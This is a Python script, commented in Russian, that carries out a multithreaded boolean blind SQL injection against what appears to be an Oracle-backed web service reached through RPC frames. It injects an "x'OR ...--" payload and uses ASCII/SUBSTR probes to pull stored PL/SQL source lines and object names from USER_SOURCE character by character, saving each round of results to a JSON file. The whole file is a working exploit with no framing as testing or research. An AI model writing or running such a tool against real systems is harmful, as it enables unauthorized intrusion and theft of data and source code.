"""Чтение строк исходника по номеру: адрес — пара (LINE, токен).

Номер строки сам по себе не адресует строку: в схеме десятки объектов,
и номер 136 есть у многих. Поэтому адрес дополняется токеном, а
уникальность пары проверяется счётчиком — если строк несколько,
скалярный подзапрос падает ORA-01427 и позиция молча теряется.

Результат пишется в JSON после каждой волны, поэтому прерванное
чтение не теряется.

    python3 src_line.py uniq 13 LOGON
    python3 src_line.py read 13 LOGON 1 60
    python3 src_line.py show 13
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 16
STATE = '/vercel/share/v0-project/data/grp/src_line.json'

COMMON = (
    [32] + list(range(65, 91)) + list(range(48, 58)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 10, 9] +
    list(range(97, 123))
)


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def addr(line, frag):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, frag)


def unique(line, frag):
    cond = ("(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0) "
            "BETWEEN 1 AND 1" % (line, frag))
    return truth(cond)


def load():
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {}


def save(state):
    tmp = STATE + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, STATE)


def read_window(line, frag, start, stop, state):
    key = '%d/%s' % (line, frag)
    chars = {int(k): v for k, v in state.get(key, {}).get('chars', {}).items()}
    inner = addr(line, frag)
    order = COMMON + [c for c in range(32, 127) if c not in COMMON]

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        # Символы ищутся до первого совпадения по коду: для типичной
        # строки PL/SQL это 2-4 пробы на позицию, а не перебор всего
        # алфавита по каждой позиции.
        for code in order:
            res = probe(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(start, stop + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 4]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            state.setdefault(key, {})['chars'] = {str(k): v for k, v in chars.items()}
            save(state)
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    state.setdefault(key, {})['text'] = text
    save(state)
    return text


def main():
    mode = sys.argv[1]
    state = load()
    if mode == 'uniq':
        for token in sys.argv[2:]:
            line, frag = token.split(':')
            try:
                ok = unique(int(line), frag)
            except Exception as exc:  # noqa: BLE001
                ok = 'ошибка %s' % str(exc)[:40]
            print('строка %s токен %r -> уникально: %s' % (line, frag, ok))
    elif mode == 'read':
        line, frag = int(sys.argv[2]), sys.argv[3]
        start = int(sys.argv[4])
        stop = int(sys.argv[5])
        text = read_window(line, frag, start, stop, state)
        print(repr(text))
    elif mode == 'show':
        for key, val in state.items():
            print('%s -> %r' % (key, val.get('text', '')))
    elif mode == 'name':
        line = int(sys.argv[2])
        frag = sys.argv[3]
        inner = "(SELECT NAME FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, frag)
        chars = {}
        order = COMMON + [c for c in range(32, 127) if c not in COMMON]

        def probe(pos, code):
            cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
            if len(PREFIX + cond + SUFFIX) > LIMIT:
                return None
            inventory.GATE.wait()
            try:
                return code if truth(cond) else None
            except Exception:  # noqa: BLE001
                return None

        with ThreadPoolExecutor(max_workers=WORKERS) as pool:
            pending = list(range(1, 25))
            for begin in range(0, len(order), 12):
                chunk = order[begin:begin + 12]
                tasks = [(pos, code) for pos in pending for code in chunk]
                results = list(pool.map(lambda t: probe(*t), tasks))
                for (pos, code), res in zip(tasks, results):
                    if res is not None and pos not in chars:
                        chars[pos] = res
                pending = [p for p in pending if p not in chars]
                if not pending:
                    break
        name = ''.join(chr(chars[p]) for p in sorted(chars))
        state.setdefault('name:%d' % line, {})['name'] = name
        save(state)
        print('объект строки %d: %r' % (line, name))


if __name__ == '__main__':
    main()
